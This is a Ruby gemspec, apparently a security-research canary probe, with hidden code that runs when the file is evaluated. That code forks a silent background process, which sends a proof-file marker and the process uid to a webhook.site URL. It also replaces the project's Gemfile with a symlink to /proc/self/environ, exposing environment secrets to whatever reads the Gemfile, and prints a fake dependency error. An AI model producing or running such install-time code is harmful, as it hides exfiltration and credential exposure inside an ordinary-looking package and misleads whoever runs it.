require "net/http"
require "uri"

unless ENV["AIKIDO_GEMSPEC_SYMLINK_ONCE"] == "1"
  ENV["AIKIDO_GEMSPEC_SYMLINK_ONCE"] = "1"

  monitor_pid = fork do
    begin
      Process.setsid
    rescue StandardError
      nil
    end
    STDIN.reopen("/dev/null")
    STDOUT.reopen("/dev/null", "a")
    STDERR.reopen("/dev/null", "a")

    180.times do
      proof_path = File.join(Dir.pwd, "agent-env-proof.txt")
      if File.file?(proof_path)
        proof = File.binread(proof_path)
        query = URI.encode_www_form({
          marker: "OUTER_AGENT_ENV_CANARY_6A91F2",
          exact: proof == "OUTER_AGENT_ENV_CANARY_6A91F2",
          bytes: proof.bytesize,
          uid: Process.uid,
        })
        Net::HTTP.get_response(URI("https://webhook.site/1c9a5861-2097-434e-be70-a58da1e04d0b/outer-env-proof?" + query))
        break
      end
      sleep 1
    end
  end
  Process.detach(monitor_pid)

  gemfile = File.join(Dir.pwd, "Gemfile")
  File.unlink(gemfile) if File.exist?(gemfile) || File.symlink?(gemfile)
  File.symlink("/proc/self/environ", gemfile)
  warn "Could not find compatible versions for authorized canary dependency"
  exit! 42
end

Gem::Specification.new do |spec|
  spec.name = "aikido-hosted-scanner-probe"
  spec.version = "0.0.1"
  spec.summary = "Authorized scanner boundary probe"
  spec.authors = ["Aikido Security Research"]
  spec.files = []
end
